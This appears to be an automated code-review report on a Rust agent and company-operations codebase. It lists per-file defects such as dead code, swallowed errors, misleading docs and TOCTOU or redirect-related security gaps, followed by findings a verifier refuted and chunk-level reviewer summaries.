- [296](src/navigation/indexer.rs:296) **dead-code**: TopicModel::compute_centroid has no callers anywhere in the repo (grep confirms zero call sites); fit() calls the free function compute_centroid() directly instead, so the #[allow(dead_code)] is masking genuinely unreachable code rather than a false positive.

### `src/onboard.rs`

- [151](src/onboard.rs:151) **misleading**: The doc comment lists "competitive" as an accepted answers-map key, but the mappings table at line 167 (and the test at line 887-889) actually reads the key "competitors"; "competitive" is only the belief *category*, never a lookup key, so a caller following the doc would supply the wrong key and silently get no belie…

### `src/optimize_anything/evaluator.rs`

- [40](src/optimize_anything/evaluator.rs:40) **copy-paste**: Hardcodes localhost:11434 instead of using OLLAMA_HOST/OLLAMA_PORT via the normalize_ollama_host_port helper that ollama_client.rs uses; this evaluator will silently fail to reach Ollama in any deployment where Ollama isn't on localhost, even though the rest of the codebase supports remote hosts. The same hardcoded li…

### `src/optimize_anything/mod.rs`

- [97](src/optimize_anything/mod.rs:97) **copy-paste**: Same hardcoded-localhost pattern as evaluator.rs:40 (see that finding); OptimizationSession::run ignores any OLLAMA_HOST/OLLAMA_PORT configuration.
- [368](src/optimize_anything/mod.rs:368) **copy-paste**: Same hardcoded-localhost pattern as evaluator.rs:40 (see that finding); evaluate_synthesis ignores any OLLAMA_HOST/OLLAMA_PORT configuration.

### `src/paperclip/intelligence.rs`

- [202](src/paperclip/intelligence.rs:202) **swallowed-error**: When a failed task's capability_refs entry has a missing or non-string 'ref' field, this silently substitutes the literal 'unknown' as the capability_id and still emits a real CapabilityDegraded signal for it, masking malformed upstream data instead of logging or skipping it.

### `src/personal/business_pack.rs`

- [137](src/personal/business_pack.rs:137) **security**: resolve_pack_file validates via symlink_metadata + canonicalize and returns the original (non-canonical) path, but callers (read_capped/read_capped_sync) reopen that same path afterward; a file swapped for a symlink in the window between the check and the open would bypass the symlink-escape protection this function e…

### `src/personal/enhanced_agent.rs`

- [1065](src/personal/enhanced_agent.rs:1065) **swallowed-error**: If persisting the heartbeat status to the ops config fails, the error is silently dropped, leaving stale ops state with no diagnostic that the write failed.

### `src/personal/hypergraph_client.rs`

- [253](src/personal/hypergraph_client.rs:253) **misleading**: connect_hypergraph() checks reachability and returns Ok(true) implying a live connection is established, but the line that would retain the client is commented out, so nothing is actually stored for later use; the function (and council_decide(), which always returns None) is never called anywhere else in the repositor…

### `src/personal/integrated_agent.rs`

- [341](src/personal/integrated_agent.rs:341) **copy-paste**: This is one of four near-identical gardening-trigger blocks in the file; unlike the other three (lines ~331-337, ~674-680, ~760-766), it omits the immediate `self.core.save().await?;` after gardening, so pruned edges/beliefs on this code path depend on the interval-gated `maybe_save()` inside the subsequent `finalize_…

### `src/personal/md_hygiene.rs`

- [609](src/personal/md_hygiene.rs:609) **dead-code**: No branch in run_hygiene_inner ever sets `action` to the literal "distilled" (actual values are "proposed", "proposal_invalid", "dry_run", "skipped*", "error*") so `files_distilled` is always 0 in the returned HygieneReport, misreporting hygiene activity to callers/logs.

### `src/rlm_v2/llm_bridge.rs`

- [310](src/rlm_v2/llm_bridge.rs:310) **misleading**: cache_stats() returns the HashMap's internal allocation capacity() instead of the configured max_size (1000 in LlmBridge::new), so any caller reading this as (used, limit) gets a meaningless, allocator-driven number instead of the real cache ceiling.

### `src/rlm_v2/mod.rs`

- [173](src/rlm_v2/mod.rs:173) **logic-error**: The truncation notice reports 'N bytes truncated' by mixing output.len() (a byte count) with max_len (a char-count limit used to compute keep_chars), so for multi-byte UTF-8 input the reported truncated-byte count is inaccurate (unit mismatch between bytes and chars).

### `src/rlm_v2/runtime.rs`

- [436](src/rlm_v2/runtime.rs:436) **misleading**: Each tool result's duration_ms is the whole iteration duration split evenly across tool calls, not a measured per-tool time, yet it is stored and later summed as if it were each tool's own duration.
- [446](src/rlm_v2/runtime.rs:446) **stub-or-fake**: Every sub-query result snapshot is hardcoded to chunk_index 0 regardless of which chunk was actually queried, per the admitting comment.

### `src/rlm_v2/trajectory.rs`

- [329](src/rlm_v2/trajectory.rs:329) **concurrency**: The symlink/regular-file check runs via a separate symlink_metadata call earlier in the function, leaving a TOCTOU window where the path could be replaced with a symlink between the check and this open.

### `src/runtime_control.rs`

- [705](src/runtime_control.rs:705) **swallowed-error**: Any network failure or non-success response from the completion-callback POST is silently discarded with no logging, unlike the URL-validation and client-build failures a few lines above which do call tracing::warn!.

### `src/scheduler/gardening.rs`

- [222](src/scheduler/gardening.rs:222) **magic-constant**: FullMaintenance hardcodes a distillation trigger of 10 experiences while the scheduled weekly DistillSkills cron job (line 300) uses min_experiences: 20, so the same skill-distillation decision fires at different, undocumented thresholds depending on which code path runs.

### `src/scheduler/worker.rs`

- [10](src/scheduler/worker.rs:10) **dead-code**: JobWorker and its AgentTaskHandler/HeartbeatHandler/CustomJobHandler traits and Default*Handler example impls are only re-exported from scheduler::mod (`pub use worker::JobWorker`) but never constructed anywhere in src/, crates/, tests/, or benches/, so this entire job-routing layer is inert.
- [146](src/scheduler/worker.rs:146) **stub-or-fake**: The surrounding comments list real health checks (hypergraph connectivity, LLM provider health, disk space, memory usage) but none are implemented; the handler always reports 'System healthy' regardless of actual state. Currently unreachable since DefaultHeartbeatHandler is never registered (see JobWorker dead-code fi…

### `src/skill_markdown.rs`

- [29](src/skill_markdown.rs:29) **slop**: The struct already has `#[serde(rename_all = "kebab-case")]` and the field is named `title`, so kebab-case('title') == 'title' already; aliasing the field to its own name is a no-op that does nothing, unlike the real cross-casing aliases used a few lines later on AgentSkillHermesMeta.

### `src/social_memory_demo.rs`

- [73](src/social_memory_demo.rs:73) **misleading**: demo_jw_cold_start never calls SocialMemory::delegation_score or reputation_score for Nova; it hand-copies the weighting formula inline and then asserts nova_score > 0.70 against its own computation, so the test would keep passing even if the real delegation_score in social_memory.rs were changed or broken.
- [466](src/social_memory_demo.rs:466) **misleading**: demo_delegation_decision claims to be a 'Real Delegation Scenario' but never calls SocialMemory::recommend_delegate/delegation_score; it recomputes each agent's score with an ad hoc local formula (including a name-string special case that only exists in the test) and asserts on that self-computed ranking rather than o…

### `src/team_api.rs`

- [822](src/team_api.rs:822) **copy-paste**: This banner reuses section number 9, already used at line 786 for 'Usage Handler'; the section-number comment was copy-pasted without bumping the counter (cosmetic, but wrong for anyone using it to navigate).

### `src/tools/api_tools.rs`

- [48](src/tools/api_tools.rs:48) **security**: If the primary client builder (which sets `redirect::Policy::none()` specifically to stop SSRF via redirect after `validate_outbound_url` checks only the initial URL) ever fails, the fallback silently uses `Client::new()`, whose default policy follows up to 10 redirects and has no request timeout, quietly dropping the…
- [722](src/tools/api_tools.rs:722) **dead-code**: The first `.replace("`", "")` already removes every backtick character, single or as part of a triple-backtick fence, so the chained `.replace("```", "")` can never find a match and is unreachable.

### `src/tools/apple_container_tool.rs`

- [51](src/tools/apple_container_tool.rs:51) **dead-code**: This public method builds a `container list --format json` command but has no caller anywhere in the crate, other crates, or scripts, leaving Apple Container sandboxes with no code path to enumerate/reap orphaned containers.

### `src/tools/calculation_tools.rs`

- [170](src/tools/calculation_tools.rs:170) **logic-error**: Any leaf token that starts with the letter 'e' (a typo, a stray identifier) silently returns the constant e instead of failing with "Cannot parse expression", masking malformed input as a valid numeric result.
- [881](src/tools/calculation_tools.rs:881) **misleading**: minutes/hours/days are derived from seconds = diff.abs(), but the displayed/returned "seconds" value is the raw signed diff, so for a negative interval the output mixes a negative seconds figure with positive minutes/hours/days (e.g. "-3661 seconds (61 minutes, 1 hours, 0 days)"), which is internally inconsistent and …

### `src/tools/coding_primitives_tools.rs`

- [606](src/tools/coding_primitives_tools.rs:606) **concurrency**: edit_resolve_apply reads the file, verifies its hash, computes `next` from that in-memory content, and only then writes; a concurrent writer that modifies the file in the window between the read and this write is silently clobbered because the write is not conditioned on the file still matching the hash at write time.

### `src/tools/company_goal_tools.rs`

- [168](src/tools/company_goal_tools.rs:168) **magic-constant**: MAX_BODY_BYTES (1024*1024) is documented and named as a byte bound but is applied via chars().take(), so multi-byte UTF-8 response bodies can retain up to ~4x the intended byte budget before this truncation kicks in.

### `src/tools/company_os_tools.rs`

- [2032](src/tools/company_os_tools.rs:2032) **swallowed-error**: company_web_run re-implements company_id resolution instead of reusing resolve_company_id_for_tool (which propagates the Result via `?`), and here the specific Err from resolve_from_llm_context (e.g. task not found, llm-context HTTP failure) is discarded via `if let Ok`; on failure the caller only ever sees the generi…
- [3484](src/tools/company_os_tools.rs:3484) **misleading**: The schema description enumerates only 5 states, but the implementation's valid_states array (lines 3536-3544) also accepts "closed" and "waiting_admin", so a caller reading the tool schema would not know two of the seven accepted states exist.
- [5972](src/tools/company_os_tools.rs:5972) **logic-error**: issued_nonce is read from a fresh /scenarios/economics/resolve call made inside this very (confirming) execute() invocation, not from the earlier draft turn that actually produced the caller's supplied_nonce, so this comparison can only ever detect a same-call coincidence rather than verify 'a distinct, later call' as…
- [7278](src/tools/company_os_tools.rs:7278) **dead-code**: The $description parameter is captured by the agent_mail_tool! macro but never used anywhere in its expansion, so the description literal passed at each of the five call sites (lines 7310-7334) is silently discarded; the real description() text is hand-duplicated separately on each Tool impl a few lines below, so the …

### `src/tools/flags_tools.rs`

- [332](src/tools/flags_tools.rs:332) **dead-code**: `existing.is_none()` was already checked and returned on the line above, so by this point `existing` is provably `Some`, `stats.flag` is not optional, and `existing.map(...)` can never yield `None`; this `else` branch is unreachable dead code.

### `src/tools/mcp_bridge.rs`

- [510](src/tools/mcp_bridge.rs:510) **slop**: `discovered_tool_to_mcp_tool` already builds a complete `McpHttpTool`, but the closure immediately unpacks that tool's name/description/schema via the `Tool` trait and rebuilds a second, functionally identical `McpHttpTool` just to attach `with_connector_ref`; the first construction's result is thrown away, which is a…

### `src/tools/mod.rs`

- [655](src/tools/mod.rs:655) **misleading**: read_operations and list_tickets (registered in ops_tools.rs, both read a YAML file from disk) and skills_list are classified read_only in canonical_tool_effect but are missing from this filesystem:read permission allowlist, so canonical_tool_permissions silently returns an empty capability list for them (falls to the…

### `src/tools/registry.rs`

- [4025](src/tools/registry.rs:4025) **dead-code**: A UUID is generated every time an auth-pause is detected on a failed tool call, then immediately discarded with `let _ = execution_id;` without being logged, returned, or passed to mark_tool_activity, unlike the analogous paused_execution_id used earlier in the human-approval wait loop (~line 3229) which is embedded i…

### `src/tools/text_tools.rs`

- [66](src/tools/text_tools.rs:66) **misleading**: This unconditionally counts every occurrence of `search` in `text` and reports it as `replacements`, but when `all=false` only one replacement is actually performed (`text.replacen(search, replace, 1)`), so the returned metadata overstates how many replacements happened.
- [557](src/tools/text_tools.rs:557) **dead-code**: The `text_diff` schema advertises a `context` parameter controlling how many context lines are shown, but `execute`/`compute_diff` never read `params.get("context")` anywhere — the parameter has no effect at all.

### `src/tools/web_run_transport.rs`

- [112](src/tools/web_run_transport.rs:112) **security**: Despite the module doc calling this 'hardened HTTP transport', `WebRunClient::new` never runs `endpoint` through `crate::tools::security::validate_endpoint`/`governed_outbound_client` and never sets `.redirect(Policy::none())`, so (unlike essentially every other outbound HTTP client in this codebase) it follows redire…

### `src/tools/web_search.rs`

- [37](src/tools/web_search.rs:37) **dead-code**: `impl Default for SearchBackend` is never called anywhere (`WebSearchTool::new()` recomputes the backend inline instead), and it is already incomplete relative to `new()`'s real precedence chain (it never considers `BRAVE_API_KEY`/`SERPER_API_KEY`). It is dead code that duplicates and could silently drift from the rea…
- [482](src/tools/web_search.rs:482) **logic-error**: `parse_duckduckgo_html` is never given the original search `query` (its signature is `(html, max_results)`), so the fallback text tries to recover the query by scanning the DuckDuckGo *response page's own HTML* for a `q=` substring, which is fragile and generally unrelated to the actual search term the user typed. Thi…

### `src/transaction_layer.rs`

- [10](src/transaction_layer.rs:10) **dead-code**: TransactionManager/Transaction are re-exported from src/lib.rs (`pub use transaction_layer::{Transaction, TransactionManager};`) but nothing outside this file's own test module ever constructs or calls them.

### `src/tui_agent_hub.rs`

- [138](src/tui_agent_hub.rs:138) **stub-or-fake**: The header's status panel shows a hardcoded "12" for the Skills count next to real counts drawn from memory data, explicitly marked as a placeholder rather than a real value.

### `src/typedb/agent_graph.rs`

- [35](src/typedb/agent_graph.rs:35) **dead-code**: Part of the orphaned src/typedb subtree; upsert_agent and the other agent-ontology writers/readers in this file have no caller anywhere in the compiled crate.

### `src/typedb/client.rs`

- [14](src/typedb/client.rs:14) **dead-code**: Part of the orphaned src/typedb subtree (see src/typedb/mod.rs finding): TypeDbClient is never constructed anywhere outside this module's own code/tests since the module isn't declared in the crate.

### `src/typedb/memory_graph.rs`

- [33](src/typedb/memory_graph.rs:33) **dead-code**: Part of the orphaned src/typedb subtree; upsert_memory and the rest of this file's hypergraph operations have no caller anywhere in the compiled crate.

### `src/typedb/promise_graph.rs`

- [48](src/typedb/promise_graph.rs:48) **dead-code**: Part of the orphaned src/typedb subtree; upsert_promise and the rest of this file's promise-theory operations have no caller anywhere in the compiled crate.

### `src/typedb/schema.rs`

- [181](src/typedb/schema.rs:181) **dead-code**: Part of the orphaned src/typedb subtree; HSM_SCHEMA and apply_schema are never invoked by anything reachable from the crate's declared modules.

### `src/vault.rs`

- [542](src/vault.rs:542) **security**: The symlink rejection is a check-then-use: symlink_metadata() is inspected but the actual read happens later via fs::File::open(path), so a file swapped for a symlink between the two calls would be followed and its contents read/exported anyway. Exploitability is low in current call sites since vault_dir is an operato…

### `src/world_controller.rs`

- [2](src/world_controller.rs:2) **dead-code**: WorldController is re-exported from src/lib.rs but `WorldController::new()` is never called anywhere else in the repository; the whole file is a unit struct with a no-op constructor.

## Refuted by the verifier (27)

- [src/bin/hsm_api.rs:7](src/bin/hsm_api.rs:7) (security/medium): The usage line recommends --host 0.0.0.0, and the binary accepts any bind address. api_router adds no authentication layer, and handlers such as /api/approvals/decide accept a caller-chosen actor, so… — *refuted:* False: src/api/mod.rs defines require_api_auth (lines 478-509) and applies it to the whole router via .layer(axum::middleware::from_fn(require_api_auth)) at line 608, deny-by-default -- every route except /api/health re…
- [src/bin/hsm_inbox_draft.rs:104](src/bin/hsm_inbox_draft.rs:104) (misleading/low): The prompt promises "paperclip context", but the Paperclip world model is an experiment that is never composed on the product path. The saved .eml holds only the raw RFC822 message, so the model is t… — *refuted:* The live repo's tools/email_tools.rs documents `read_eml`'s real "paperclip" attachment inventory (📎) feature, and EnhancedPersonalAgent::draft_email_reply's default (non-simple) path exposes exactly this `read_eml` too…
- [src/bin/integration_test.rs:154](src/bin/integration_test.rs:154) (misleading/low): Steps 1-2 only probe Ollama through OllamaClient, so setting OPENROUTER_API_KEY cannot fix a "No working model found" failure here. — *refuted:* Refuted by ollama_client.rs: the default QWEN_MODEL 'qwen3-coder:480b-cloud' matches is_cloud_model's '-cloud'/exact-string checks, and both is_available() (checks 'is_cloud_model && get_cloud_config(...).is_some()' bef…
- [src/company_os/agent_file_leases.rs:105](src/company_os/agent_file_leases.rs:105) (security/low): Conflict identity is plain Unicode lowercasing without Unicode normalization. On macOS APFS, NFC and NFD spellings of the same filename (e.g. café.rs) are one file but get different path_keys, so a s… — *refuted:* This reverses actual macOS filesystem behavior: APFS is normalization-preserving but not normalization-insensitive (the opposite of legacy HFS+, which force-stored names as NFD), so an NFC- and NFD-encoded 'café.rs' are…
- [src/company_os/claim_preparation.rs:575](src/company_os/claim_preparation.rs:575) (logic-error/low): Every other identity check binds `request.actor.trim()` (lines 318, 365, and the trimmed `actor` at 552), but the handoff binding passes the untrimmed actor. An actor with surrounding whitespace pass… — *refuted:* request.actor is indeed passed untrimmed, but company_bind_flywheel_claim_handoff applies btrim(p_actor) to every comparison it makes (lines 259-262, 272) and never stores p_actor raw, so the claimed eligibility/handoff…
- [src/company_os/company_memory_hybrid/community_tests.rs:99](src/company_os/company_memory_hybrid/community_tests.rs:99) (logic-error/low): The test claims this pins the summaries table's RLS policy, but it only checks `is_err()`. The BEFORE INSERT validation trigger reads company_memory_entries as the runtime role without the tenant GUC… — *refuted:* company_memory_entries_stored (the base table behind the company_memory_entries view since migration 20260801070000) has had RLS DISABLED since migration 20260615120000, and the live tenant-isolation inventory (config/c…
- [src/company_os/document_parse.rs:336](src/company_os/document_parse.rs:336) (security/medium): The child process's stdout/stderr are collected in full via `wait_with_output()` before `decode_output` checks them against `MAX_PARSER_OUTPUT_BYTES`, so the memory is already allocated by the time t… — *refuted:* run_capture() (document_parse.rs) polls child.try_wait() in a loop without ever reading the piped stdout/stderr, so a child trying to emit more than the OS's default pipe-buffer capacity (tens of KiB) blocks on write() …
- [src/company_os/eval_harness.rs:269](src/company_os/eval_harness.rs:269) (swallowed-error/medium): `failed_checks` and `warn_checks` only count results whose `severity` string is exactly "fail" or "warn"; `CheckFunction.severity` is a free-text DB column with no CHECK constraint (see migrations/20… — *refuted:* The DB column truly has no CHECK constraint, but every writer of si_check_functions.severity in this repo constrains it to exactly 'warn'/'fail': the migration seed and self_improvement.rs's ensure_si_seed_data (~line 2…
- [src/company_os/executor_bridge.rs:1132](src/company_os/executor_bridge.rs:1132) (security/medium): This tenant-scope check runs only after executor_list_tools() (line 1063) and the per-namespace call_executor_execute probes (lines 1094-1116) have already issued outbound requests to the local Execu… — *refuted:* `/connectors/executor/sync` maps to scope SCOPE_CONNECTORS (http_ops.rs mutation-scope rules, `contains("/connectors")`), so every request goes through `admit_company_mutation_guard`'s normal token path, which already r…
- [src/company_os/gateway.rs:752](src/company_os/gateway.rs:752) (security/medium): post_inbound scrubs external_workspace_id/external_thread_id/external_message_id with redact_secret_text before storing or hashing them (lines 232-240), but the symmetric post_outbound handler binds … — *refuted:* post_outbound's raw external_workspace_id/external_thread_id can only satisfy the company_gateway_threads lookup (gateway.rs:717-723, exact equality) when they equal what post_inbound already stored via redact_secret_te…
- [src/company_os/governed_effect.rs:176](src/company_os/governed_effect.rs:176) (logic-error/medium): For an `openapi_auto` tool, `mutating` (used to require an idempotency key) only covers POST/PUT/PATCH/DELETE, but the effect_class chosen a few lines later (line 193) treats every non-GET method as … — *refuted:* The quoted 'mutating' check (governed_effect.rs:176) and the GET/non-GET effect_class split (line 193) are real, but the HEAD/OPTIONS/TRACE case the finding hinges on never reaches settlement_state(): openapi_connector.…
- [src/company_os/http_companies.rs:3998](src/company_os/http_companies.rs:3998) (logic-error/high): time_to_first_value_hours is meant to be how long the first completed task took, but MIN(updated_at) and MIN(created_at) are independent aggregates over the whole closed-task set and can come from tw… — *refuted:* Quoted code confirmed at line 3998, but the field (time_to_first_value_hours) is grouped under "universality" next to setup_completion_rate, and the query is an aggregate MIN/MIN over the whole closed-task set rather th…
- [src/company_os/http_worker.rs:5848](src/company_os/http_worker.rs:5848) (logic-error/low): This invariant — that a fresh (non-recovered) dispatch is admitted under exactly the run/generation it proposed — is only checked in debug builds; in a release build the assertion is compiled out, so… — *refuted:* The debug_assert_eq! semantics are correctly described, but for the non-recovered (Started) path the admission tx (single construction site, line ~2291) sets `identity: candidate_identity` directly from the exact same p…
- [src/company_os/model_escalation.rs:83](src/company_os/model_escalation.rs:83) (security/medium): `validate()` rejects control characters in `model` (line 78) but has no equivalent check for `provider`; since `digest()` (lines 98-104) concatenates provider/model/effort with a single NUL-byte sepa… — *refuted:* validate() already rejects any control character (including NUL) in `model` (line 78), so digest()'s provider||0||model||0||effort stream always has model/effort segments free of 0x00; that pins the split point to the l…
- [src/company_os/review_rollout_eval.rs:308](src/company_os/review_rollout_eval.rs:308) (logic-error/medium): These 1-based-to-0-based conversions use plain u32 subtraction, unlike the rest of the same function (lines ~327-346) which explicitly uses checked_sub(1) specifically to avoid underflow. If a Source… — *refuted:* The only ReadingCoordinate constructor in the repo (push_output, reading_diff.rs:276-289) always sets output_line = output.len() after the push (>=1) and, for CoordinateKind::Source, original_start_line = physical, a co…
- [src/company_os/runtime_console.rs:127](src/company_os/runtime_console.rs:127) (misleading/low): The vLLM lane is actually gated on env_present("HSM_VLLM_BASE_URL") alone (line 123), unrelated to HSM_AGENT_CHAT_PROVIDER; the off-state note tells the operator to set a variable that has no effect … — *refuted:* HSM_AGENT_CHAT_PROVIDER is not unrelated to vLLM: agent_runtime.rs's default_order() (line 163) and provider_available() (line 194) both treat env_is(HSM_AGENT_CHAT_PROVIDER,[vllm]) as a fully effective alternate way to…
- [src/company_os/subagent_delegation.rs:336](src/company_os/subagent_delegation.rs:336) (swallowed-error/low): When a subagent's close block violates its role's declared authority, the doc comment promises the shared escalation envelope is raised, but if EscalationEnvelope::new(...) itself returns Err, that c… — *refuted:* EscalationEnvelope::new only errors on empty/oversized/non-printable scope_id or evidence, or a missing streak/threshold for ConsecutiveFailureStreak; this call site (subagent_delegation.rs:326-337, confirmed at cited l…
- [src/company_os/ttsr_runtime.rs:254](src/company_os/ttsr_runtime.rs:254) (dead-code/low): The preceding check `if canonical != policy.executable { return Err(...) }` already guarantees canonical == policy.executable by the time this line runs, so this assignment is a no-op self-assignment… — *refuted:* Path/PathBuf's PartialEq compares parsed Components, not raw bytes, so it treats paths differing only by trailing or repeated separators (e.g. "/a/b/" vs "/a/b", "/a//b" vs "/a/b") as equal; the check at line 248 does n…
- [src/company_os/ttsr_runtime.rs:448](src/company_os/ttsr_runtime.rs:448) (logic-error/medium): arm_cleanup() has already committed (documented as 'must commit before the adapter can create any ephemeral state'), but if adapter_factory() fails here — exactly the documented race the closure's re… — *refuted:* run_governed_ttsr_with_factory is only ever invoked (outside test code) via run_execution in worker.rs, whose outer match distinguishes TtsrRuntimeError::Execution (already recorded inline) from every other variant and …
- [src/company_os/workflow_contract.rs:580](src/company_os/workflow_contract.rs:580) (swallowed-error/high): When a contract violation is recorded with action_taken=="aborted", the UPDATE that actually flips the workflow's phase to 'failed' has its Result discarded (`let _ = ... .execute(&mut *tx).await;`).… — *refuted:* Quoted code matches src/company_os/workflow_contract.rs:580 exactly. But record_governed_receipt_tx (tool_catalog.rs:207-226) runs its INSERT via fetch_one(&mut **tx) on the SAME tx and propagates errors with `.map_err(…
- [src/company_os/workflow_economics/pilot_metrics.rs:675](src/company_os/workflow_economics/pilot_metrics.rs:675) (swallowed-error/low): If serializing the completeness enum ever fails or yields something other than a JSON string, this silently substitutes the literal string "insufficient" as the persisted completeness_grade column in… — *refuted:* CompletenessGrade (workflow_economics.rs:150-157) is a plain fieldless enum with #[serde(rename_all="snake_case")], so serde_json::to_value on it cannot fail and cannot produce anything but a JSON string; the .ok().and_…
- [src/company_os/workspace_publish_journal.rs:198](src/company_os/workspace_publish_journal.rs:198) (logic-error/low): This presence check lists every EffectSettled-only field except receipt_event_id, so validate() would accept a Begun/Suspended/Terminal event that also carries a stray receipt_event_id, unlike every … — *refuted:* Refuted: workspace_publish_journal.rs lines 198-207 show effect_fields_present already ORs in `self.receipt_event_id.is_some()` (line 205), so a stray receipt_event_id in Begun/Suspended/Terminal phases is rejected exac…
- [src/harness/table_understanding.rs:298](src/harness/table_understanding.rs:298) (logic-error/low): `after` is computed via `.trim_start()` on the slice following the keyword, but the whitespace trimmed off is not added back into the `search_start` advance, so `search_start` under-counts by the num… — *refuted:* table_understanding.rs:298 confirmed as a real character-count slip, but it is trivial: keyword.len() >= 4 guarantees search_start still strictly advances every iteration (no loop/no runaway), the shortfall only rescans…
- [src/main.rs:2421](src/main.rs:2421) (magic-constant/low): Hardcodes an exact Python minor version instead of the generic `python3`; on any machine whose default python3 isn't precisely 3.12 (the repo's own environment notes record a macOS box on Python 3.9.… — *refuted:* The invoked script's own shebang and docstring (`lars/export-to-duckdb.py`: `#!/usr/bin/env python3.12`, "Also runnable directly: python3.12 lars/export-to-duckdb.py") pin the same exact version, so this is a deliberate…
- [src/personal/enhanced_agent.rs:1873](src/personal/enhanced_agent.rs:1873) (logic-error/high): should_use_council() is checked before should_use_hermes() in the dispatch chain and, unlike should_use_ralph()/should_use_hermes(), has no exclusion for Company OS worker prompts (no check for "## Y… — *refuted:* Every real Company OS worker/reviewer dispatch site (http_ops.rs auto-dispatch, http_worker.rs manual+resumed dispatch via prompt_program::protected_worker_prompt, company_ralph.rs reviewer) unconditionally builds the p…
- [src/personal/enhanced_agent.rs:2347](src/personal/enhanced_agent.rs:2347) (logic-error/medium): should_use_rlm() only excludes Company OS worker prompts via this single marker, unlike should_use_ralph()/should_use_hermes() which check seven markers including "company_create_task"/"company os"; … — *refuted:* Same routing guarantee applies: resumed worker turns reuse `envelope.prompt_raw`, which was itself built with the "/agent " prefix by prompt_program::protected_worker_prompt (http_worker/prompt_program.rs:16), so a foll…
- [src/reward.rs:112](src/reward.rs:112) (slop/low): DatasetTaskEvaluator::evaluate only constructs a WeightedTaskEvaluator with the same weights and forwards to it, adding no behavior of its own — a wrapper that only forwards. — *refuted:* The description is accurate — DatasetTaskEvaluator::evaluate (reward.rs:112) does just build a WeightedTaskEvaluator and forward — but it is a harmless, purely stylistic indirection with no observable defect (DatasetTas…

## Reader notes per chunk

- **c001** (Opus 5.5, 53 raw) `src/AGENTS.md` → `src/auth.rs`: agent_core is a legacy pi-agent-core clone whose parts do not fit together. The transport's per-response tool ids collide with the loop's replay cache, cache_control and attachments are dropped by every transport, the EventBus is never emitted to, and in default builds the default DirectTransport always errors. The api/ and auth layers show similar gaps between what the code claims and what it does: council_propose returns fake acceptance, PersistentAuthManager::load panics under teamd's tokio:…
- **c002** (Opus 5.5, 52 raw) `src/autocontext/agent_loop.rs` → `src/autonomous_team.rs`: The autocontext module is a plausible-looking learning loop whose bookkeeping mostly does not work: persisted hints and playbooks always pass the relevance filter, success_count resets to 1, and failure_count is never written. It also has no tool allowlist, yet runs LLM-chosen, side-effecting tools several times per tick using the user's message as the scenario. In autonomous_team.rs, routing relies on raw substring keyword matching, the load paths turn corrupt state into silent defaults that a…
- **c003** (Opus 5.5, 45 raw) `src/batch_runner.rs` → `src/bin/hsm_archviz.rs`: I read every line of all 12 segments. The chunk is mostly research and experiment scaffolding (batch_runner, the conductord/agentd daemons, deep_test). The recurring problems are simulated or derived metrics presented as measurements, `let _ =`/`.ok()` discards that are then reported as success, and deep_test checks that pass unconditionally or cannot fail. The network daemons (conductord, hsm_a2a_adapter, hsm-api) have no authentication and rely only on a loopback default bind. Apart from the …
- **c004** (Opus 5.5, 57 raw) `src/bin/hsm_autoreason.rs` → `src/bin/hsm_longmemeval.rs`: All 23 segments were read in full. This chunk is mostly CLI and eval binaries: the operational ones (hsm_console, hsm_daemon, hsm_creds, hsm_diagnostic) have real security and honesty gaps, such as a false \"(source redacted)\" on JSON imports, DB URLs and vault passphrase leaking into the diagnostic bundle, echoed passphrases, and \"started\" logs for disabled workers. The eval harnesses (hsm_eval, hsm_hil_eval, hsm_longmemeval) have metric and flag bugs that skew reported numbers, plus an LLM…
- **c005** (Opus 5.5, 47 raw) `src/bin/hsm_longmemeval_agent_chat.rs` → `src/bin/integration_test.rs`: These are eval, bench and operator binaries. The most serious defects are in hsm_longmemeval_agent_chat: the `--with-verifier` check never fires because of `contains("SUPPORTED")`, and the retry predicate can never match, since anyhow context and reqwest 0.12's Display both hide the matched strings. Across the chunk, error results are routinely dropped (`_err`, `let _ =`, `unwrap_or_default`, `.ok()`) and then reported as success or scored as misses, and clap `bool` flags with `default_value_t …
- **c006** (Opus 5.5, 73 raw) `src/bin/investigate.rs` → `src/coder_assistant/renderer.rs`: The chunk is dominated by legacy personal-agent and HSM binaries whose CLI and TUI surfaces print success for things that do not happen: config set, /model switching, gateway "active", "Recorded outcome", dataset load, chat interactive mode. Several daemon loops also discard persistence, policy and DB errors. The CASS subsystem is a placeholder presented as semantic retrieval (hash-bit embeddings, empty composition paths, direction-arbitrary PageRank, dead relevance boosts), and it is wired int…
- **c007** (Opus 5.5, 59 raw) `src/coder_assistant/schemas.rs` → `src/company_os/acp_refusal_recorder.rs`: The chunk's weight is coder_assistant/tools.rs, which has many security layers that leak: the evidence and SLO inputs to the Ouroboros gate are fabricated to just clear its thresholds, the network boundary is a substring/URL-token heuristic, sandbox failure falls back to no sandbox, the write tool follows symlinks out of the workspace, and error outputs skip redaction. communication/* is an admitted legacy simulation module with several plain logic errors (duplicate delivery, TTL unit mismatch,…
- **c008** (Opus 5.5, 19 raw) `src/company_os/adapter_protocol.rs` → `src/company_os/adoption_packets.rs`: All four segments were read in full. admission_control.rs is a carefully built read model with strong DB-backed tests, but its admin check is a copy of a name-based SQL predicate found across the codebase, and this copy lacks the AG-3 `adapter_type IS NULL` guard that sibling checks have. It also stamps origin='system' through a branch that can never take its other arm. adoption_packets.rs contains a unit test whose assertion cannot pass, which suggests the root lib tests are not run routinely.…
- **c009** (Opus 5.5, 22 raw) `src/company_os/agent_channel.rs` → `src/company_os/agent_chat_queue.rs`: agent_channel.rs is carefully written transactional code with thorough tests. Its real defects cluster in the newer delayed-delivery feature: cursor readers lose delayed messages, overdue age is measured from created_at, the pending cap has no bound or expiry, and deliver_at is left out of the idempotency and signature fingerprints. The HTTP layer also has drift: actor resolution differs between routes, GET handlers stamp token usage, and the membership receipt payloads differ between paths. In…
- **c010** (Opus 5.5, 18 raw) `src/company_os/agent_chat_skill_routing.rs` → `src/company_os/agent_hooks.rs`: All four files were read in full. The code is careful and governance-heavy, but its binding checks are loose: the agent-hook verifier approvals and receipts are matched by client-chosen call_id without binding tool/input/actor, and agent_hooks treats a 0 budget as unlimited where admission_control treats it as a hard cap. Recurring secondary themes are stale or over-claiming module docs (file leases "not yet live", "every mutation serializes"), dead code advertised as a capability (agent_defini…
- **c011** (Opus 5.5, 17 raw) `src/company_os/agent_runs.rs` → `src/company_os/agent_substrate_state.rs`: agent_runs.rs is mostly careful governed-mutation code: tenant transactions, row locks, and ledger-first reconciliation. Its defects cluster where spellings or conventions drift between modules ('zeron-desktop' vs 'zeron_desktop', grant issuance vs orphan reconciliation) and in the one handler (feedback promotion) that still uses let _ = inside a transaction. The findings are unverified by any build or test run (cargo was forbidden). The desktop-grant cross-principal renewal and the attended-ru…
